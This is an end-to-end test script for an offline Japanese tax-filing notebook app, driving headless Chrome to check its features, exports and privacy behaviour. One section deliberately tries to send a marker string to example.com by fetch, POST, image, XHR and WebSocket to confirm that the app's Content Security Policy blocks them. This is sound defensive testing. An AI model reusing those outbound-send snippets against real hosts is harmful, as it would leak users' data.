// 配布 zip を展開して、file:// で 申告ノート.html をヘッドレス Chrome で実際に操作する確認（CDP直接・依存なし）。
// 使い方: npm run release && node scripts/e2e.mjs
//  - 日本語・空白を含む場所に展開して file:// で開く
//  - 外部への通信が1件も起きないこと（Network のログ ＋ CSP）を確かめる
//  - 書き出し（医療費集計フォーム xlsx・.ics・JSON）を本当にダウンロードして中身を検査する
//  - 画面写真を docs/screenshots/ に保存する
import { spawn } from 'node:child_process';
import { setTimeout as sleep } from 'node:timers/promises';
import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path'; import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const SN = require('../src/index.js');
const root = path.resolve(path.dirname(new URL(import.meta.url).pathname), '..');
const ver = require('../package.json').version;
const chrome = process.env.CHROME || 'google-chrome';
const shots = path.join(root, 'docs', 'screenshots'); fs.mkdirSync(shots, { recursive: true });

const work = fs.mkdtempSync(path.join(os.tmpdir(), 'shinkoku-e2e-'));
const base = path.join(work, '申告ノート 検証 フォルダ'); fs.mkdirSync(base);
const zipPath = path.join(root, 'release', 'shinkoku-note-v' + ver + '.zip');
if (!fs.existsSync(zipPath)) { console.error('先に npm run release を実行してください'); process.exit(2); }
const files = await SN.zip.unzip(new Uint8Array(fs.readFileSync(zipPath)));
for (const [name, data] of Object.entries(files)) { const p = path.join(base, name); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, data); }
const dir = path.join(base, 'shinkoku-note-v' + ver);
const html = path.join(dir, '申告ノート.html');
const fileURL = new URL('file://' + encodeURI(html)).href;
const dlDir = path.join(work, 'downloads'); fs.mkdirSync(dlDir);
const outDir = path.join(root, 'tests', 'e2e-out'); fs.rmSync(outDir, { recursive: true, force: true }); fs.mkdirSync(outDir, { recursive: true });

// --- Chrome の起動（CI で、デバッグ用ポートが応答する前に進んでしまうことがあったので、応答を待ってから始め、だめなら1回だけ起動し直す）
const STARTUP_TIMEOUT_MS = +(process.env.E2E_STARTUP_TIMEOUT_MS || 30000);   // 1回の起動で、デバッグ用ポートの応答を待つ上限
const LAUNCH_ATTEMPTS = 2;                                                    // 最初の起動 ＋ 起動し直し1回

// /json/version を繰り返し読み、webSocketDebuggerUrl が入るまで待つ
async function waitForDebugger(inst, timeoutMs) {
  const deadline = Date.now() + timeoutMs;
  let last = '（まだ一度も応答なし）';
  while (Date.now() < deadline) {
    if (inst.spawnError) return { ok: false, why: 'Chrome を起動できませんでした: ' + inst.spawnError.message + '（CHROME=' + chrome + '）' };
    if (inst.exit) return { ok: false, why: 'Chrome が途中で終了しました（終了コード ' + inst.exit.code + (inst.exit.signal ? '、シグナル ' + inst.exit.signal : '') + '）' };
    try {
      const r = await fetch('http://127.0.0.1:' + inst.port + '/json/version');
      const v = await r.json();
      if (v && typeof v.webSocketDebuggerUrl === 'string' && v.webSocketDebuggerUrl) return { ok: true, version: v };
      last = '/json/version は応答しましたが webSocketDebuggerUrl がありません';
    } catch (e) { last = (e.cause && e.cause.code) || e.message; }
    await sleep(250);
  }
  return { ok: false, why: Math.round(timeoutMs / 1000) + '秒たっても Chrome のデバッグ用ポート（127.0.0.1:' + inst.port + '）が応答しませんでした。最後の状態: ' + last };
}

// デバッグ用ポートが応答するまで起動する。だめなら Chrome を止めて、別のポート・別のプロファイルでもう1回だけ起動する
async function launchChrome() {
  const failures = [];
  for (let attempt = 1; attempt <= LAUNCH_ATTEMPTS; attempt++) {
    const port = 9333 + Math.floor(Math.random() * 500);
    const inst = { attempt, port, spawnError: null, exit: null, stderr: '' };
    inst.proc = spawn(chrome, ['--headless=new', '--no-sandbox', '--disable-gpu', '--allow-file-access-from-files=false', '--remote-debugging-port=' + port, '--user-data-dir=' + path.join(work, 'profile-' + attempt), 'about:blank'], { stdio: ['ignore', 'ignore', 'pipe'], detached: true });   // detached: 別のプロセスグループにして、起動し直しのときに子プロセスごと止められるようにする
    inst.proc.on('error', (e) => { inst.spawnError = e; });
    inst.proc.on('exit', (code, signal) => { inst.exit = { code, signal }; });
    inst.proc.stderr.on('data', (d) => { inst.stderr = (inst.stderr + d).slice(-2000); });
    const t0 = Date.now();
    const w = await waitForDebugger(inst, STARTUP_TIMEOUT_MS);
    if (w.ok) {
      if (attempt > 1) console.log('Chrome を起動し直して、デバッグ用ポートの応答を確認しました（' + attempt + '回目）');
      return inst;
    }
    failures.push(attempt + '回目（ポート ' + port + '、' + ((Date.now() - t0) / 1000).toFixed(1) + '秒）: ' + w.why + (inst.stderr.trim() ? '\n    Chrome の出力: ' + inst.stderr.trim().split('\n').slice(-5).join('\n    ') : ''));
    stopChrome(inst);
    if (attempt < LAUNCH_ATTEMPTS) console.error('Chrome の起動 ' + attempt + '回目がだめだったので、起動し直します: ' + w.why);
  }
  const err = new Error('Chrome を ' + LAUNCH_ATTEMPTS + '回起動しましたが、どちらもデバッグ用ポートが応答しませんでした。ブラウザでの確認（e2e）は実行できていません（アプリの不具合とは限りません。Chrome があるか、CHROME の指定を確かめてください）。\n  - ' + failures.join('\n  - '));
  err.startup = true;
  throw err;
}

// Chrome とその子プロセスを止め、出力のパイプも閉じる（パイプが開いたままだと、確認が終わっても node が終了しない）
function stopChrome(inst) {
  if (!inst || !inst.proc) return;
  try { process.kill(-inst.proc.pid, 'SIGKILL'); } catch (e) { try { inst.proc.kill('SIGKILL'); } catch (e2) { /* すでに終了 */ } }
  try { inst.proc.stderr.destroy(); } catch (e) { /* */ }
  inst.proc.unref();
}


let chromeInst = null;
let ws, id = 0; const pending = new Map(); const errors = [], requests = [], violations = [], failed = new Map(), responded = new Set();
const isLocal = (u) => /^(file|blob|data|about):/.test(u);
const external = () => requests.filter((r) => !isLocal(r.url));
const checks = []; const ok = (name, cond, extra) => { checks.push([name, !!cond, extra]); };
try {
  chromeInst = await launchChrome();
  const port = chromeInst.port;
  let target;
  for (let i = 0; i < 40 && !target; i++) { try { const r = await fetch('http://127.0.0.1:' + port + '/json/list'); target = (await r.json()).find((t) => t.type === 'page'); } catch (e) { /* 待つ */ } if (!target) await sleep(250); }
  if (!target) { const err = new Error('操作用のページが見つかりませんでした'); err.startup = true; throw err; }
  ws = new WebSocket(target.webSocketDebuggerUrl);
  await new Promise((r) => ws.addEventListener('open', r));
  ws.addEventListener('message', (m) => {
    const d = JSON.parse(m.data);
    if (d.id && pending.has(d.id)) { pending.get(d.id)(d); pending.delete(d.id); return; }
    if (d.method === 'Runtime.exceptionThrown') errors.push(d.params.exceptionDetails.exception ? d.params.exceptionDetails.exception.description : d.params.exceptionDetails.text);
    if (d.method === 'Network.requestWillBeSent') requests.push({ id: d.params.requestId, url: d.params.request.url, method: d.params.request.method });
    if (d.method === 'Network.loadingFailed') failed.set(d.params.requestId, d.params.blockedReason || d.params.errorText);
    if (d.method === 'Network.responseReceived') responded.add(d.params.requestId);
    if (d.method === 'Log.entryAdded' && /Content Security Policy|violates/i.test(d.params.entry.text)) violations.push(d.params.entry.text);
  });
  const send = (method, params) => new Promise((r) => { const i = ++id; pending.set(i, r); ws.send(JSON.stringify({ id: i, method, params })); });
  const ev = async (expr) => { const r = await send('Runtime.evaluate', { expression: expr, awaitPromise: true, returnByValue: true }); if (r.result.exceptionDetails) throw new Error(expr.slice(0, 120) + ' → ' + JSON.stringify(r.result.exceptionDetails).slice(0, 400)); return r.result.result.value; };
  await send('Runtime.enable'); await send('Page.enable'); await send('Network.enable'); await send('Log.enable'); await send('DOM.enable');
  await send('Page.setDownloadBehavior', { behavior: 'allow', downloadPath: dlDir });
  await send('Emulation.setDeviceMetricsOverride', { width: 1180, height: 900, deviceScaleFactor: 1, mobile: false });
  const stub = () => ev('window.confirm=()=>true; window.print=()=>{window.__printed=(window.__printed||0)+1}; true');
  const open = async () => { await send('Page.navigate', { url: fileURL }); await sleep(1200); await stub(); };
  const J = JSON.stringify;
  const click = (sel) => ev('(()=>{const e=document.querySelector(' + J(sel) + '); if(!e) throw new Error("no " + ' + J(sel) + '); e.click(); return true})()');
  const setVal = (sel, v, evt) => ev('(()=>{const e=document.querySelector(' + J(sel) + '); if(!e) throw new Error("no " + ' + J(sel) + '); e.value=' + J(v) + '; e.dispatchEvent(new Event("input",{bubbles:true})); e.dispatchEvent(new Event(' + J(evt || 'change') + ',{bubbles:true})); return true})()');
  const check = (sel, on) => ev('(()=>{const e=document.querySelector(' + J(sel) + '); e.checked=' + (on ? 'true' : 'false') + '; e.dispatchEvent(new Event("change",{bubbles:true})); return true})()');
  const text = (sel) => ev('(document.querySelector(' + J(sel || 'main') + ')||{}).textContent||""');
  const setFile = async (sel, file) => { const r = await send('Runtime.evaluate', { expression: 'document.querySelector(' + J(sel) + ')' }); await send('DOM.setFileInputFiles', { files: [file], objectId: r.result.result.objectId }); await sleep(700); };
  const waitFile = async (pred, ms = 8000) => { for (let t = 0; t < ms; t += 150) { const f = fs.readdirSync(dlDir).filter((x) => !x.endsWith('.crdownload')).find(pred); if (f) { await sleep(150); return path.join(dlDir, f); } await sleep(150); } return null; };
  const tab = async (t) => { await click('#tabs [data-tab=' + t + ']'); await sleep(120); };
  const hideToast = () => ev('document.querySelector("#toast").classList.remove("show"); true');
  const shot = async (name) => { await hideToast(); await sleep(250); const r = await send('Page.captureScreenshot', { format: 'png', captureBeyondViewport: true }); fs.writeFileSync(path.join(shots, name + '.png'), Buffer.from(r.result.data, 'base64')); };
  const shotTop = async (name) => { await hideToast(); await sleep(250); const r = await send('Page.captureScreenshot', { format: 'png' }); fs.writeFileSync(path.join(shots, name + '.png'), Buffer.from(r.result.data, 'base64')); };

  // ===== 1. file:// で開く =====
  await open();
  ok('file:// で開ける（日本語・空白入りの場所）', (await ev('location.protocol')) === 'file:' && (await text()).includes('来年はそのまま引き継げる'));
  ok('画面が出る（JS例外なし）', errors.length === 0, errors[0]);
  await shotTop('01-はじめての画面');

  // ===== 2. 外へ出ないこと =====
  const MARK = '検証用ヒミツ';
  const attempts = await ev('(async()=>{const r={}; const name=' + J(MARK) + ';' +
    'r.fetch = await fetch("https://example.com/?n="+encodeURIComponent(name)).then(()=>"sent").catch(()=>"blocked");' +
    'r.fetchNta = await fetch("https://www.nta.go.jp/").then(()=>"sent").catch(()=>"blocked");' +
    'r.post = await fetch("https://example.com/",{method:"POST",body:name}).then(()=>"sent").catch(()=>"blocked");' +
    'r.img = await new Promise(res=>{const i=new Image(); i.onload=()=>res("sent"); i.onerror=()=>res("blocked"); i.src="https://example.com/p.png?n="+encodeURIComponent(name); setTimeout(()=>res("blocked"),1500)});' +
    'r.xhr = await new Promise(res=>{try{const x=new XMLHttpRequest(); x.open("GET","https://example.com/?n="+name); x.onload=()=>res("sent"); x.onerror=()=>res("blocked"); x.send()}catch(e){res("blocked")}});' +
    'r.ws = await new Promise(res=>{try{const w=new WebSocket("wss://example.com/"); w.onopen=()=>res("sent"); w.onerror=()=>res("blocked"); setTimeout(()=>res("blocked"),1500)}catch(e){res("blocked")}});' +
    'return r})()');
  await sleep(300);
  ok('外部への送信（fetch / 国税庁へのfetch / POST / 画像 / XHR / WebSocket）は、すべて失敗する', ['fetch', 'fetchNta', 'post', 'img', 'xhr', 'ws'].every((k) => attempts[k] === 'blocked'), J(attempts));
  ok('Chrome が外部への要求を CSP で止めた（応答を受け取ったものは0件）', external().length > 0 && external().every((r) => failed.get(r.id) === 'csp' && !responded.has(r.id)), J(external().map((r) => [r.method, r.url.slice(0, 40), failed.get(r.id)])));
  ok('CSP: default-src / connect-src / form-action が none', await ev('(()=>{const c=document.querySelector(\'meta[http-equiv="Content-Security-Policy"]\').content; return c.includes("connect-src \'none\'") && c.includes("form-action \'none\'") && c.includes("default-src \'none\'")})()'));
  const extBefore = external().length;

  // ===== 3. 始める → 家族を足す → 医療費を入れる =====
  await setVal('#w-label', '母'); await setVal('#w-name', '検証 花子'); await click('[data-act=start]'); await sleep(200);
  ok('始めると「はじめに」に名前と年が出る', /検証 花子さんの 令和8年分/.test(await text()), (await text()).slice(0, 80));
  await tab('people'); await setVal('#np-label', '父'); await setVal('#np-name', '検証 太郎'); await click('[data-act=addperson]'); await sleep(150);
  ok('家族を追加できる', /検証 太郎/.test(await ev('document.querySelector("#ptable").innerHTML')));
  await tab('medical');
  await setVal('#m-payee', 'ひかり薬局', 'input');
  ok('名前から区分を自動で選ぶ（薬局→医薬品購入）', await ev('document.querySelector("input[name=m-cat][value=drug]").checked && !document.querySelector("input[name=m-cat][value=treat]").checked'));
  await setVal('#m-paid', '1,230'); await setVal('#m-date', '3/5'); await click('[data-act=addmed]'); await sleep(200);
  ok('1件ずつ追加できる（3/5 → 2026-03-05、1,230 → 1,230円）', /2026-03-05/.test(await text('#medlist')) && /1,230円/.test(await text('#medlist')));
  ok('追加のあと日付と人は残る（続けて入れやすい）', (await ev('document.querySelector("#m-date").value')) === '3/5');
  // 番号の遮断
  await setVal('#m-payee', '1234 5678 9012', 'input');
  ok('12桁の数字を書くと、その場で赤く知らせる', /12桁以上/.test(await text('.gmsg')));
  await setVal('#m-paid', '100'); await click('[data-act=addmed]'); await sleep(150);
  ok('12桁の数字は保存しない', /12桁以上/.test(await text('#m-msg')) && !(await ev('localStorage.getItem("shinkoku-note.v1")')).includes('1234 5678 9012'));
  await setVal('#m-payee', 'マイナンバーカードの暗証番号 1234', 'input'); await click('[data-act=addmed]'); await sleep(150);
  ok('「暗証番号」などの言葉は保存しない', /暗証|マイナンバー/.test(await text('#m-msg')) && !(await ev('localStorage.getItem("shinkoku-note.v1")')).includes('暗証'));
  // 貼り付け
  const paste = fs.readFileSync(path.join(dir, 'examples', '貼り付けの例.txt'), 'utf8').replace(/^\uFEFF/, '');
  await setVal('#paste', paste, 'input'); await click('[data-act=readpaste]'); await sleep(200);
  ok('貼り付けたメモを読み取り、4件OKと表示', /4件 取り込めます/.test(await text('#preview')), await text('#preview'));
  await shot('03-貼り付けの読み取り');
  await click('[data-act=commit]'); await sleep(200);
  ok('取り込むと医療費が5件になる', /入れた医療費（5件）/.test(await text()));
  // 交通費
  await setVal('#t-fac', 'みどり整形外科（架空）'); await setVal('#t-mode', 'bus'); await setVal('#t-carrier', 'みどりバス（架空）'); await setVal('#t-fare', '230'); await setVal('#t-times', '3'); await click('[data-act=addtr]'); await sleep(150);
  ok('交通費（往復×3回）を追加できる', /1,380円/.test(await text()));
  // 取り込み用JSON（Grok スキルの例）
  await setFile('#f-any', path.join(dir, 'examples', '取り込み用JSONの例.json')); await sleep(300);
  ok('取り込み用JSONを読み取る（医療費3・交通費1・書類1）', /5件 取り込めます/.test(await text('#preview')), await text('#preview'));
  await click('[data-act=commit]'); await sleep(200);
  ok('取り込み用JSONを取り込める（貼り付けと同じ1件は二重に入れない）', /入れた医療費（7件）/.test(await text()) && /同じ物 1件/.test(await text('#toast')), await text('#toast'));
  // xlsx 書き出し
  await setVal('#sogo', '890000'); await sleep(150);
  ok('総所得金額等を入れると医療費控除の目安を出す（出典つき）', /医療費控除 /.test(await text()) && /No\.1120/.test(await text()));
  await click('[data-act=xlsx]');
  const xf = await waitFile((f) => f.endsWith('.xlsx'));
  ok('医療費集計フォーム（xlsx）がダウンロードされる', !!xf, fs.readdirSync(dlDir).join(','));
  if (xf) {
    const p = await SN.medical.parseForm(new Uint8Array(fs.readFileSync(xf)));
    const sum = p.rows.reduce((a, r) => a + r.paid, 0);
    const exp = await ev('(()=>{const s=SNApp; return SN.medical.totals(s.V,s.Y,s.P).paid})()');
    ok('ダウンロードした xlsx を読み戻すと、画面の合計と同じ', p.version === 'Ver.3.1' && sum === exp && p.rows.length > 0, J({ sum, exp, n: p.rows.length }));
    fs.copyFileSync(xf, path.join(outDir, 'e2e-医療費集計フォーム.xlsx'));
  }
  ok('書き出しのあと要確認（作成コーナーで読めるか）を表示', /要確認/.test(await text('#xlsx-msg')));
  await shot('02-医療費');

  // ===== 4. 書類・届く時期・振り分け・手順書 =====
  await tab('docs');
  await ev('(()=>{const s=document.querySelector("#d-kind"); s.value="生命保険料控除証明書"; return true})()');
  await click('[data-act=adddoc]'); await sleep(150);
  const nDocs = await ev('document.querySelectorAll("#doctable tr[data-doc]").length');
  await setVal('#doctable tr[data-doc] [data-dk=location]', '居間の棚・青いファイル');
  await click('#doctable [data-recv]'); await sleep(150);
  ok('書類の置き場所を書き、受け取った日を記録できる', nDocs >= 4 && /居間の棚/.test(await ev('JSON.stringify(SNApp.V)')) && /受け取った|取り消す/.test(await text('#doctable')), String(nDocs));
  await setVal('#doctable [data-dk=location]', '口座番号 1234567 の通帳の横'); await sleep(100);
  ok('置き場所の欄にも口座番号は書けない', !(await ev('JSON.stringify(SNApp.V)')).includes('1234567'));
  await tab('schedule');
  ok('届く時期: 年金の源泉徴収票と申告期間が出る', /公的年金等の源泉徴収票が届く/.test(await text()) && /2027-02-16〜2027-03-15/.test(await text()));
  await click('[data-act=ics]'); const icsF = await waitFile((f) => f.endsWith('.ics'));
  const icsT = icsF ? fs.readFileSync(icsF, 'utf8') : '';
  ok('.ics がダウンロードされ、申告期間と通知が入っている', /BEGIN:VCALENDAR/.test(icsT) && /DTSTART;VALUE=DATE:20270216/.test(icsT) && /TRIGGER:-P1D/.test(icsT));
  await tab('flow');
  ok('振り分け: 年金だけ＋医療費 → 確定申告（要確認は収入の入力待ち）', /医療費控除/.test(await text('#flowres')) && /確定申告/.test(await text('#flowres')));
  await setVal('[data-fln=pensionIncome]', '1990000'); await sleep(100); await setVal('[data-fln=otherIncome]', '0'); await sleep(100);
  ok('年金の収入を入れると「出すと戻る可能性」と住民税の注意', /出すと戻る可能性/.test(await text('#flowres')) && /住民税/.test(await text('#flowres')));
  await tab('guides'); await click('[data-act=print]');
  ok('手順書（本人用）が出て、印刷を呼べる', /手順書/.test(await text('#guide')) && (await ev('window.__printed')) === 1);

  // ===== 5. 保存 → 再読み込み → 開く =====
  await click('[data-act=savejson]'); const jf = await waitFile((f) => f.endsWith('.json'));
  const jt = jf ? fs.readFileSync(jf, 'utf8') : '';
  let loaded = null; try { loaded = SN.model.load(jt); } catch (e) { /* */ }
  ok('ファイルに保存（JSON）でき、読み直せる', loaded && loaded.people.length === 2);
  ok('保存したファイルに番号・禁止語が入っていない', !/1234 5678 9012|暗証|1234567/.test(jt));
  fs.copyFileSync(jf, path.join(outDir, 'e2e-保存.json'));
  await open();
  ok('開き直しても、このパソコンに残っている（自動保存）', /検証 花子さんの 令和8年分/.test(await text()));
  // 来年を始める（引き継ぎ）
  await setVal('#sel-year', '2027'); await sleep(150); await click('[data-act=newyear]'); await sleep(150);
  ok('来年分は「規則が未収録（要確認）」と出す', /未収録|まだ収録していません/.test(await text()));
  await tab('docs');
  ok('来年分に書類の置き場所が引き継がれる（受け取りは空に戻る）', /居間の棚/.test(await ev('JSON.stringify([...document.querySelectorAll("#doctable input")].map(i=>i.value))')) && /去年から/.test(await text('#doctable')) && !/取り消す/.test(await text('#doctable')));
  await tab('medical');
  ok('来年分の医療費は空から（去年の病院名は候補に残る）', /入れた医療費（0件）/.test(await text()) && (await ev('document.querySelectorAll("#payees option").length')) >= 3);

  // ===== 6. 練習用の家族（架空）と画面写真 =====
  await tab('people'); await click('[data-act=demo]'); await sleep(250);
  ok('練習用の家族: 去年の結果（11,800円）が最初に出る', /11,800円/.test(await text()) && /試験 梅子さんの 令和8年分/.test(await text()));
  await shot('04-はじめに（練習用の家族）');
  await tab('medical'); await shot('05-医療費（練習用の家族）');
  ok('練習用の家族: 医療費合計 169,010円、タクシー1件は対象外', /169,010円/.test(await text('#med-total')) && /タクシー代 1件は書き出していません/.test(await (async () => { await click('[data-act=xlsx]'); await sleep(200); return text('#xlsx-msg'); })()));
  const dxf = await waitFile((f) => /試験梅子\.xlsx$/.test(f)); if (dxf) fs.copyFileSync(dxf, path.join(outDir, 'demo-医療費集計フォーム.xlsx'));
  ok('練習用の家族の xlsx もダウンロードされる', !!dxf);
  await tab('pension'); await shot('06-年金・保険料');
  await tab('docs'); await shot('07-書類の置き場所');
  await tab('schedule'); await shot('08-届く時期');
  await tab('flow'); await shot('09-年末調整か確定申告か');
  await tab('guides'); await shot('10-手順書（本人用）');
  await click('input[name=gk][value=helper]'); await sleep(150); await ev('(()=>{const e=document.querySelector("input[name=gk][value=helper]"); e.dispatchEvent(new Event("change",{bubbles:true})); return true})()'); await sleep(150);
  ok('手順書（手伝う人用）: 暗証番号は本人が入力', /暗証番号は本人が入力/.test(await text('#guide')));
  await shot('11-手順書（手伝う人用）');
  await ev('(()=>{const e=document.querySelector("input[name=gk][value=memo]"); e.checked=true; e.dispatchEvent(new Event("change",{bubbles:true})); return true})()'); await sleep(150);
  ok('親に渡す準備メモ', /届いたら入れておいてほしい物/.test(await text('#guide')));
  await shot('12-親に渡す準備メモ');
  await send('Emulation.setDeviceMetricsOverride', { width: 420, height: 900, deviceScaleFactor: 1, mobile: true }); await tab('home'); await shotTop('13-スマホ幅'); await send('Emulation.setDeviceMetricsOverride', { width: 1180, height: 900, deviceScaleFactor: 1, mobile: false });
  // 消す
  await tab('people'); await click('[data-act=wipe]'); await sleep(150);
  ok('このパソコンから消すと、ブラウザに何も残らない', (await ev('localStorage.getItem("shinkoku-note.v1")')) === null && /はじめに/.test(await text()));

  ok('操作中のJS例外なし', errors.length === 0, errors.join(' | ').slice(0, 400));
  ok('操作中に外部への要求は増えていない', external().length === extBefore, J(external().slice(extBefore).map((r) => r.url)));
} catch (e) {
  if (e.startup) { console.error(e.message); process.exitCode = 3; } else { console.error(e); checks.push(['例外なく最後まで実行', false, e.message]); }
} finally {
  try { ws && ws.close(); } catch (e) { /* */ }
  stopChrome(chromeInst);
}
let bad = 0;
for (const [n, c, x] of checks) { console.log((c ? 'OK  ' : 'NG  ') + n + (c || x == null ? '' : '  → ' + x)); if (!c) bad++; }
console.log('\n' + (checks.length - bad) + '/' + checks.length + ' OK' + (bad ? '（' + bad + '件 NG）' : ''));
if (bad) process.exitCode = 1;
